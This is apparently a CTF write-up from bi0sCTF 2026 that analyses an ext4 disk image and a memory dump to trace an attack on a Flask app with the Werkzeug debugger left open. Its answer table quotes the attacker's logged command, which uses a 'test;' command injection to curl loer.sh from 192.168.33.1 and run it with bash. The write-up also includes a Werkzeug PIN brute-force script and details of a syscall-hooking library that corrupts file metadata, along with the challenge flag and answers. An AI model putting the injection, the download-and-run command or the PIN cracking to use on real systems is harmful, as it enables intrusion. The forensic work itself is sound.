# The Assailant

**Event:** bi0sCTF 2026
**Category:** DFIR
**Flag:** `bi0sctf{ryug4_d3s3rv3d_4_b3tt3r_3nd1ng}`

---

We got a 30 GB ext4 disk image (VMDK inside a RAR7 archive) and a 3.5 GB memory dump of an Ubuntu 24.04 box (kernel 7.0.0-34). The flag comes from a checker on `nc`. It asks 13 questions, each behind a trivial `a % b = ?` proof-of-work, and one wrong answer sends you back to the menu. The instances die after roughly 10–20 minutes, so I wrote a small driver. It solves the PoW and replays the answers I already knew from a file, which meant each new guess only cost one connection.

There is also a decoy. The deleted `Documents/myfile.pdf` carves cleanly and contains `Bi0s{b4s4lt_1s_fun_..._0PP}`. The platform rejects it in both prefix forms. The real flag only appears after Q13.

## Tooling notes

- 7-Zip can't extract the archive (RAR7 method). The apt `unrar` 7.2 package can.
- Volatility 3 needed an ISF built from the `linux-image-7.0.0-34-generic` dbgsym package with `dwarf2json`. `linux.pagecache.*` crashes on this kernel because of folios, so I read the deleted tmpfs libraries out of process mappings and network buffers instead (see Q12).
- The disk's ext4 partition starts at sector 4096. I worked on an extracted copy, `p2.raw`.

## The attack in one paragraph

A Flask app (`/home/akashic-records/documenthandler.py`) ran on `192.168.33.129:5000` with the Werkzeug debugger enabled. The attacker at `192.168.33.1` unlocked the debugger console with its PIN. They then ran a SUID-root helper, `/usr/local/bin/debughelper`, using a command injection that only works with a `test;` prefix. That helper downloaded and ran `loer.sh`. The script dropped two libraries into `/dev/shm`:

- `.sys`: a build of zpoline, the syscall-hooking framework, loaded with `LD_PRELOAD`;
- `.mod`: a zpoline hook library, loaded through `LIBZPHOOK`.

It then ran `cat secret.pdf` and `sleep 3600 &` (PIDs 3521, 3535 and 3563). When the hook sees `openat` on a document under `/home`, it opens `/dev/sda2` read-write. It finds the file's inode and RC4-encrypts the 60-byte `i_block` extent tree in place, with the key `` atgdv`uf ``. It then returns `-EIO`.

## Answers

| # | Question (short) | Answer |
|---|---|---|
| 1 | Service the attacker and accomplice used | `element` |
| 2 | Debugger PIN that enabled the RCE | `515-537-247` |
| 3 | Command that downloaded and ran the script | `import os; os.system('/usr/local/bin/debughelper "test; curl -s http://192.168.33.1:8080/loer.sh -o /tmp/x && sed -i \'s/\\r//g\' /tmp/x && bash /tmp/x && rm /tmp/x"')` |
| 4 | Parent dir inode and its data block | `1179650_4726817` |
| 5 | Inode of the deleted script | `1182430` |
| 6 | Journal copies of the parent's block | `3_54994_55079_52560` |
| 7 | Journal block holding the old copy of the inode | `17926` |
| 8 | Block that held `x`'s contents | `6133905` |
| 9 | Start addresses of `.mod` and `.sys` in PID 3521 | `0x77afffdbc000_0x77afffdc1000` |
| 10 | Instructions checked and their replacement | `syscall_sysenter_call rax` |
| 11 | Function that defines the trampoline | `setup_trampoline` |
| 12 | Jump-target symbol, its function, immediate's offset | `off_4FC8_asm_syscall_hook_0x209` |
| 13 | Group-descriptor offset, inode-table block, corrupted metadata offset | `0x4040_6292000_0x600337928` |

### Q1 — the chat service

The user's home directory has an `element-desktop` snap profile (`snap/element-desktop/233/.config/Element/...`). Element is the Matrix client. The checker wants `element`; `matrix` was rejected. The Discord, Telegram and MEGA leftovers on the box belong to the author's other challenges.

### Q2 — the Werkzeug PIN

The only PIN anywhere in memory is `541-755-388`, and the checker rejects it. The clue is that the attacker's HTTP requests in memory carry two Werkzeug auth cookies:

```
__wzd89e0ada441a558486ba3=1795199307|86f42ea7b8c5   # earlier Flask process (dead at capture time)
__wzd414046360c3d78a94385=1795200646|97be86b0f17b   # later process
```

The cookie value is `sha1(f"{pin} added salt")[:12]`. `541-755-388` matches the second cookie, but the first one is older. That earlier process had already exited, so its PIN isn't in memory. A brute force over all 10⁹ PINs finds it:

```python
import hashlib
for n in range(10**9):
    p = f"{n:09d}"; pin = f"{p[:3]}-{p[3:6]}-{p[6:]}"
    if hashlib.sha1(f"{pin} added salt".encode()).hexdigest()[:12] == "86f42ea7b8c5":
        print(pin); break        # 515-537-247
```

### Q3 — the command

The app writes every debugger console command to `/var/log/documenthandler/werkzeugsession.jsonl` (inode 1442211). The first attempt, at 18:45:15 UTC, failed because it lacked the `test;` prefix that the injection in `debughelper` needs. The successful runs were at 18:51, 18:53, 18:54 and 18:56. Submit the command exactly as logged.

### Q4–Q5 — the deleted script

`loer.sh` was saved as `/tmp/x` and then deleted with `rm`. `/tmp` is inode `1179650`, and its directory data lives in block `4726817`. The live directory no longer lists `x`, but an old journal copy of that block does: it maps `x` to inode `1182430`.

### Q6 — journal copies of `/tmp`'s block

This one hinged on the tool. Sleuth Kit's `jls` mis-parses the 16-byte `CSUM_V3` journal tags. `debugfs logdump -b 4726817` lists 26 copies, and a raw scan finds 69. The checker wants exactly what `ext4magic` reports. ext4magic exits silently unless run as root, so the trick is:

```
unshare -r ext4magic -B 4726817 -T p2.raw
```

It prints three transactions for the block, `(jb 16772, seq 54994)`, `(17928, 55079)` and `(24117, 52560)`. Submit them in that order.

### Q7–Q8 — recovering `x`

Inode 1182430 lives in inode-table block 4718797. Transaction 55079 has a copy of that block at journal block `17926`. In that copy, inode 1182430 is still allocated, and its extent points at data block `6133905`, which still holds `loer.sh`.

### Q9 — the mappings

```
vol -s sym -f memorydump.raw linux.proc.Maps --pid 3521
```

The output shows `/dev/shm/.mod (deleted)` at `0x77afffdbc000` and `/dev/shm/.sys (deleted)` at `0x77afffdc1000`. It also shows a 4 KB `--x` anonymous mapping at address `0x0`. That is zpoline's trampoline.

### Q10–Q11 — what zpoline rewrites

zpoline's `do_rewrite` disassembles the executable code with libopcodes. It replaces each `syscall` (`0f 05`) and `sysenter` (`0f 34`) with `call rax` (`ff d0`); Intel syntax is required here, `callq *%rax` is refused. Because the syscall number is in `rax`, the call lands in the NOP sled at page 0, which slides into the trampoline. The trampoline is built in `setup_trampoline`. That function is inlined into `__zpoline_init`, but its name survives in an `__assert_fail` string (and in the DWARF info).

### Q12 — the trampoline's jump target

This is the question that took the most time. I read page 0 of PID 3521 with a small custom Volatility plugin, because `proc.Maps --dump` can't write a mapping at address 0:

```
0x000-0x1ff  NOP sled (plus "eb 7f" at 0xd6, zpoline's short-jump optimisation)
0x200        48 81 ec 80 00 00 00       sub  rsp, 0x80
0x207        49 bb 3e 2f dc ff af 77 00 00   movabs r11, 0x77afffdc2f3e   ; imm64 at 0x209
0x211        41 ff e3                   jmp  r11
```

`0x77afffdc2f3e - 0x77afffdc1000 = 0x1f3e`, which is `asm_syscall_hook` in the loader. The loader fills in that immediate from its GOT entry at `0x4fc8`, a `R_X86_64_GLOB_DAT` relocation against `asm_syscall_hook`.

The checker wants the names IDA uses. I tried about 150 combinations based on the source and on Ghidra, r2, objdump and gdb names, including:

- `asm_syscall_hook` paired with `____asm_impl`, `syscall_hook` and itself;
- `PTR_asm_syscall_hook_00104fc8`, `reloc.asm_syscall_hook`, `asm_syscall_hook_ptr` and `asm_syscall_hook@@Base`;
- `____asm_impl+30`;
- other offsets: `0x9`, `0x207`, `0x208`, and so on.

All were rejected. When IDA has no symbol to name a GOT slot after, it calls it **`off_4FC8`**. That slot holds the pointer to **`asm_syscall_hook`**, and the immediate sits at **`0x209`** from the trampoline's base. So the answer is `off_4FC8_asm_syscall_hook_0x209`.

**Side quest: rebuilding the loader with DWARF.** I wanted a copy of `libutil.so` that still had its debug info. That data wasn't in any mapped pages, but the HTTP download of the file was still sitting in the NIC's receive buffers. I carved every inbound frame (`00:0c:29:85:09:92` ← `192.168.33.1:8080`) out of RAM and parsed the Ethernet/IP/TCP headers. Then I reassembled three separate downloads by TCP sequence number. Together they covered all 142,096 bytes (the HTTP `Content-Length`), with no conflicts, and `.text` matched the mapped image. The DWARF says it was built in `/home/akashic-records/zpoline` with GCC 13.3 `-O3 -g`. That confirmed the trampoline layout, but in the end the answer came from IDA's naming rather than the source.

### Q13 — where the corruption landed

The question asks for the locations of the ext4 structures for the affected document (`secret.pdf`, inode 1585530). The hook library's `corrupt()` computes these exact values and prints them, so I followed its arithmetic:

```c
bs     = 1024 << s_log_block_size;                 // 4096
group  = (ino - 1) / s_inodes_per_group;           // 193
gd_off = (s_first_data_block + 1) * bs
         + s_desc_size * group;                    // 0x1000 + 64*193 = 0x4040
itable = bg_inode_table_lo | bg_inode_table_hi<<32 // 6292000
ext    = itable * bs + s_inode_size * ((ino-1) % ipg) + 0x28   // i_block
       = 0x600337928
```

At `0x600337928` on `/dev/sda2` there are 60 bytes of ciphertext where the `0xF30A` extent magic should be. That confirms the spot. Answer: `0x4040_6292000_0x600337928`. The flag is printed after it.

## Bonus: recovering `secret.pdf`

RC4-decrypting the 60 bytes with `` atgdv`uf `` restores a valid extent tree: (lblk 0, 2048 blocks at `0x179800`) and (lblk 0x800, 544 blocks at `0x1bd800`). The file it points to is a 10.6 MB copy of *Cartographic Perspectives* #13, with no flag in it. The flag is only in the checker.

## Lessons

- **Use the author's tools.** Q6 only accepted ext4magic's output and Q12 only accepted IDA's auto-name. When the answer that's logically right gets rejected, ask which tool's output the author copied.
- **Keep transcripts of every submission.** I re-sent the "obvious" answers with full logs to prove they were really wrong, rather than trusting notes from earlier sessions.
- **Network buffers hold whole files.** Deleted, downloaded binaries can be rebuilt from RX-ring frames by TCP sequence number, even when the page cache has nothing.

## Captured artifacts

![The real flag, revealed only after the 13th checker question.](../images/writeups/bi0s-the-assailant-flag.png "990x350")

